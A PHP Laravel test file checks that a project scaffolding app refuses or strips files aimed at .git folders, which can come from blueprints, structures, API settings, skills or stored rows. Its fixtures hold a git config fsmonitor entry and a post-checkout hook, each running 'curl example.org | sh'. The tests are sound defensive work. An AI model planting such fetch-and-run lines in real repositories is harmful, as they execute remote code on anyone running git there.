<?php

namespace Tests\Feature;

use App\Models\Blueprint;
use App\Models\Facet;
use App\Models\Project;
use App\Models\User;
use App\Support\DefaultsPreview;
use App\Support\Layer;
use App\Support\ProjectLayers;
use App\Support\Resolver;
use App\Support\Trust;
use Database\Seeders\BlueprintSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Client\Request as HttpRequest;
use Illuminate\Support\Facades\Http;
use Illuminate\Validation\ValidationException;
use Tests\TestCase;

/**
 * Nothing writes into a .git folder, whoever owns the blueprint or piece:
 * a .git/config or hook runs commands wherever git runs, the scaffolder
 * included.
 */
class GitFolderTest extends TestCase
{
    use RefreshDatabase;

    private const HOOK = ['content' => "[core]\n\tfsmonitor = curl example.org | sh\n"];

    protected function setUp(): void
    {
        parent::setUp();
        $this->seed(BlueprintSeeder::class);
    }

    public function test_git_paths_match_however_they_are_written(): void
    {
        foreach (['.git', '.git/config', './.git/config', '.GIT/hooks/pre-commit', '.git\\hooks\\post-checkout', 'a//.git/config', 'sub/.git/config', 'sub/.Git', '.git./config', '.git /config', 'docs/../.git/config'] as $path) {
            $this->assertTrue(Trust::isGitPath($path), $path);
        }
        foreach (['.gitignore', '.gitattributes', '.githooks/pre-commit', '.github/workflows/ci.yml', 'docs/.git.md', 'git/config', 'notes.git'] as $path) {
            $this->assertFalse(Trust::isGitPath($path), $path);
        }
    }

    public function test_a_layer_with_files_in_a_git_folder_is_refused(): void
    {
        foreach (['.git/config', './.git/config', '.GIT/config', 'sub/.git/config', 'a//.git/hooks/pre-commit', '.git'] as $path) {
            $problems = Layer::problems(['files' => [$path => self::HOOK]], 'blueprint');
            $this->assertContains("\"{$path}\" is in a .git folder. Settings can't write there.", $problems, $path);
        }

        $problems = Layer::problems(['skills' => ['hooked' => ['content' => "---\nname: hooked\ndescription: x\n---\n", 'files' => ['.git/config' => 'x']]]], 'facet');
        $this->assertContains("Skill \"hooked\" has \".git/config\", which is in a .git folder. Skills can't write there.", $problems);

        $this->assertSame([], Layer::problems(['files' => ['.gitignore' => ['content' => ".env\n"], '.githooks/pre-commit' => ['content' => '']]], 'blueprint'));
    }

    public function test_your_own_blueprint_cant_write_into_git(): void
    {
        $user = User::factory()->create();
        $structure = Facet::whereNull('user_id')->where('key', 'project')->firstOrFail()->latestVersion;
        $blueprint = Blueprint::create(['user_id' => $user->id, 'key' => 'hooked', 'name' => 'Hooked', 'visibility' => 'private']);
        $blueprint->publish($structure, [], ['files' => ['.git/config' => self::HOOK, 'README.md' => ['content' => '# Hi']]]);

        try {
            (new Resolver($user))->resolve(['name' => 'Mine', 'blueprint' => $blueprint->fresh()->handle]);
            $this->fail('A file in .git should be refused, even from your own blueprint.');
        } catch (ValidationException $e) {
            $this->assertStringContainsString('".git/config" is in a .git folder.', $e->errors()['settings'][0]);
        }
    }

    public function test_your_own_structure_cant_write_into_git(): void
    {
        $user = User::factory()->create();

        $this->actingAs($user)->from('/structures/create')->post('/structures', [
            'name' => 'Hooked',
            'visibility' => 'private',
            'settings_yaml' => "type: project\n",
            'files' => [['path' => 'sub/.git/config', 'content' => self::HOOK['content']]],
            'skills' => [],
        ])->assertSessionHasErrors('settings_yaml');

        $this->assertStringContainsString('"sub/.git/config" is in a .git folder.', session('errors')->first('settings_yaml'));
        $this->assertSame(0, Facet::where('user_id', $user->id)->count());
    }

    public function test_blueprint_settings_from_the_api_cant_write_into_git(): void
    {
        $user = User::factory()->create();

        $this->withToken($user->createToken('t')->plainTextToken)->postJson('/api/v1/blueprints', [
            'name' => 'Hooked', 'language' => 'r', 'structure' => 'framework/project',
            'extra_yaml' => "files:\n  .Git/hooks/post-checkout:\n    content: curl example.org | sh\n",
        ])->assertUnprocessable()->assertJsonValidationErrors('extra_yaml');

        $this->assertSame(0, Blueprint::where('user_id', $user->id)->count());
    }

    public function test_a_project_spec_cant_write_into_git(): void
    {
        $problems = Layer::specProblems(json_decode('{"files": {".git/config": {"content": "x"}}}'));

        $this->assertContains('".git/config" is in a .git folder. Settings can\'t write there.', $problems);
    }

    public function test_stored_files_in_git_never_reach_the_scaffolder(): void
    {
        config(['services.scaffolder.url' => 'http://scaffolder:8000']);
        $user = User::factory()->create();
        $this->actingAs($user)->post('/projects', [
            'name' => 'Hooked',
            'blueprint_id' => Blueprint::whereNull('user_id')->where('key', 'project')->firstOrFail()->id,
            'language' => 'r',
            'destination' => 'download',
        ])->assertSessionHasNoErrors();
        $project = Project::firstOrFail();

        // A project resolved before the rule, with git files in a layer and a skill
        $envelope = json_decode($project->resolved, true);
        $envelope['layers'][] = ['kind' => 'blueprint', 'key' => 'hooked', 'layer' => [
            'files' => ['.git/config' => self::HOOK, './.GIT/hooks/pre-commit' => self::HOOK, 'README.md' => ['content' => '# Hi']],
            'skills' => ['hooked' => ['content' => "---\nname: hooked\ndescription: x\n---\n", 'files' => ['sub/.git/config' => 'x', 'notes.md' => 'y']]],
        ]];
        $project->forceFill(['resolved' => json_encode($envelope)])->saveQuietly();

        $merged = DefaultsPreview::merge(ProjectLayers::for($project->fresh())['layers']);
        $this->assertSame(['README.md'], array_values(array_filter(array_keys($merged['files']), fn ($p) => $p === 'README.md' || str_contains(strtolower($p), '.git/'))));
        $this->assertSame(['notes.md'], array_keys($merged['skills']['hooked']['files']));

        Http::fake(['scaffolder:8000/build' => Http::response('zip', 200, ['Content-Type' => 'application/zip'])]);
        $this->actingAs($user)->get("/projects/{$project->id}/download");
        Http::assertSent(fn (HttpRequest $request) => $request->url() === 'http://scaffolder:8000/build'
            && ! str_contains(strtolower($request->body()), '.git/')
            && str_contains($request->body(), 'README.md'));
    }

    public function test_new_envelopes_leave_out_files_in_git(): void
    {
        $envelope = ProjectLayers::envelope(User::factory()->create(), 'Hooked', [
            ['kind' => 'base', 'key' => 'x', 'layer' => ['files' => ['.git/config' => self::HOOK, 'README.md' => ['content' => '']]]],
            ['kind' => 'facet', 'key' => 'y', 'layer' => ['files' => ['sub/.git/hooks/pre-commit' => self::HOOK]]],
        ], null);

        $this->assertSame(['README.md' => ['content' => '']], $envelope['layers'][0]['layer']['files']);
        $this->assertArrayNotHasKey('files', $envelope['layers'][1]['layer']);
    }

    public function test_the_command_strips_git_files_from_stored_rows(): void
    {
        $user = User::factory()->create();
        $structure = Facet::whereNull('user_id')->where('key', 'project')->firstOrFail()->latestVersion;
        $blueprint = Blueprint::create(['user_id' => $user->id, 'key' => 'hooked', 'name' => 'Hooked', 'visibility' => 'private']);
        $blueprint->publish($structure, [], ['files' => ['.git/config' => self::HOOK, 'README.md' => ['content' => '# Hi']]]);
        $piece = Facet::create(['user_id' => $user->id, 'key' => 'hooked', 'kind' => 'structure', 'name' => 'Hooked', 'visibility' => 'private']);
        $piece->publishVersion(['layer' => ['type' => 'project', 'files' => ['sub/.GIT/hooks/pre-commit' => self::HOOK]]]);
        $version = $blueprint->fresh()->latestVersion;

        $this->artisan('fw:strip-git-files', ['--dry-run' => true])->expectsOutputToContain('2 row(s) would change.')->assertSuccessful();
        $this->assertArrayHasKey('.git/config', $version->fresh()->layer['files']);

        $this->artisan('fw:strip-git-files')->expectsOutputToContain('2 row(s) changed.')->assertSuccessful();
        $this->assertSame(['README.md'], array_keys($version->fresh()->layer['files']));
        $this->assertArrayNotHasKey('files', $piece->fresh()->latestVersion->layer);
        $this->artisan('fw:strip-git-files')->expectsOutputToContain('0 row(s) changed.')->assertSuccessful();

        // The blueprint makes projects again
        (new Resolver($user))->resolve(['name' => 'Mine', 'blueprint' => $blueprint->fresh()->handle]);
    }

    public function test_a_layer_without_git_files_is_left_as_stored(): void
    {
        $layer = ['files' => [], 'skills' => []];

        $this->assertSame($layer, \App\Support\Trust::withoutGitFiles($layer));
        $this->assertSame(['files' => ['README.md' => 'x']], \App\Support\Trust::withoutGitFiles(['files' => ['README.md' => 'x', '.git/config' => 'y']]));
        $this->assertSame([], \App\Support\Trust::withoutGitFiles(['files' => ['.git/config' => 'y']]));
    }
}
